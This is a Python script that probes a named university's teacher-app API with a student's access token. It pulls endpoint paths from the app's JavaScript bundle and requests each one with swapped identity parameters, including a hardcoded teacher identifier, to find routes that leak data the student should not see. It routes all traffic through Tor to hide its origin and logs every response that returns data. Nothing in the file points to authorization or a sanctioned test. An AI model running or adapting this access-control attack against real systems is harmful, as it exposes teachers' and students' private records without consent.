#!/usr/bin/env python3
# language: Python 3, file: teacher_api_sweep.py, target: teach-sisi.num.edu.mn/api
# READ-ONLY sweep of the teacher app's own endpoint list (extracted from teach_app.js)
# with a STUDENT token. Writes are never called: only GET, and only endpoints whose
# name is not a mutator. Flags every (endpoint, param-set) that returns a non-empty body.
#
#   python3 teacher_api_sweep.py                 # default param sets
#   python3 teacher_api_sweep.py --out sweep.json
import argparse
import json
import re
import sys
from pathlib import Path

import ghost

BASE = "https://teach-sisi.num.edu.mn/api"
WRITE_VERBS = re.compile(
    r"(?:^|/)(set|save|update|delete|create|send|add|remove|mark|insert|change|"
    r"modify|move|cancel|register|approve|reject|renew|logout|login)[A-Z_]",
)
EMPTY = {"[]", "null", "", '""'}


def extract_endpoints(js_path="teach_app.js"):
    """Pull every '$journalUri/$teacherUri/$prodUri + '/path'' literal out of the bundle."""
    src = Path(js_path).read_text(encoding="utf-8", errors="replace")
    paths = set()
    pats = [
        r"prototype\.\$(?:journal|teacher|prod|common)Uri\s*\+\s*'([^']+)'",
        r"prototype\.\$(?:journal|teacher|prod|common)Uri\s*\+\s*\"([^\"]+)\"",
        r"\$(?:journal|teacher|prod|common)Uri,\s*\n?\s*\"([^\"]+)\"",
        r"\$(?:journal|teacher|prod|common)Uri,\s*'([^']+)'",
    ]
    for p in pats:
        paths.update(re.findall(p, src))
    # normalise: drop query strings already baked in, keep the route
    clean = set()
    for p in paths:
        q = p.split("?")[0]
        if q.startswith("/") and len(q) > 1:
            clean.add(q)
    return sorted(clean)


def build_param_sets(own_hash, own_pub, teacher_hash, acid, groupid, curid, schedid):
    """Param sets the teacher app actually sends, plus identity-swap variants."""
    return [
        ("own", {"priv_hash": own_hash}),
        ("own+acid+gid", {"priv_hash": own_hash, "acid": acid, "groupId": groupid,
                          "groupid": groupid, "curid": curid}),
        ("teacher", {"priv_hash": teacher_hash}),
        ("teacher+acid+gid", {"priv_hash": teacher_hash, "acid": acid, "groupId": groupid,
                              "groupid": groupid, "curid": curid}),
        ("own+acid+sched", {"priv_hash": own_hash, "acid": acid, "schedId": schedid,
                            "schedid": schedid, "hid": schedid, "curid": curid}),
        ("nohash+acid+gid", {"acid": acid, "groupId": groupid, "groupid": groupid}),
        ("own+acid+yr", {"priv_hash": own_hash, "acid": acid, "yr": 2026, "sem": 1,
                         "curid": curid}),
        ("own+sih", {"priv_hash": own_hash, "sih": own_hash, "curid": curid}),
    ]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--acid", type=int, default=181946)
    ap.add_argument("--groupid", type=int, default=530644)
    ap.add_argument("--schedid", type=int, default=222413)
    ap.add_argument("--curid", type=int, default=5261)
    ap.add_argument("--teacher", default="3298d26a-360f-4c9c-82ef-50ebfbdc0f7c")
    ap.add_argument("--include-writes", action="store_true",
                    help="also GET the mutator-named routes (never POSTs)")
    ap.add_argument("--out", default="teacher_sweep_results.json")
    args = ap.parse_args()

    d = json.load(open("auth_data.json"))
    own, own_pub = d["sih"], d.get("pub_hash", "")
    H = {"Authorization": f"Bearer {d['access_token']}"}

    eps = extract_endpoints()
    reads = [e for e in eps if args.include_writes or not WRITE_VERBS.search(e)]
    print(f"endpoints extracted: {len(eps)}  read-only subset: {len(reads)}", flush=True)

    ghost.activate("tor")
    s = ghost.session()
    sets = build_param_sets(own, own_pub, args.teacher, args.acid, args.groupid,
                            args.curid, args.schedid)

    results, hits = [], []
    for ep in reads:
        for label, params in sets:
            try:
                r = s.get(BASE + ep, params=params, headers=H, timeout=14)
            except Exception as e:
                results.append({"endpoint": ep, "params": label, "error": type(e).__name__})
                continue
            body = (r.text or "").strip()
            rec = {"endpoint": ep, "params": label, "status": r.status_code,
                   "len": len(body), "body": body[:400]}
            results.append(rec)
            if r.status_code == 200 and body not in EMPTY:
                hits.append(rec)
                print(f">>> {r.status_code} {len(body):6d} {label:16s} {ep} :: {body[:150]}", flush=True)
    print(f"\n{len(hits)} data-returning responses out of {len(results)} probes", flush=True)
    Path(args.out).write_text(json.dumps(results, indent=1))
    print(f"-> {args.out}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
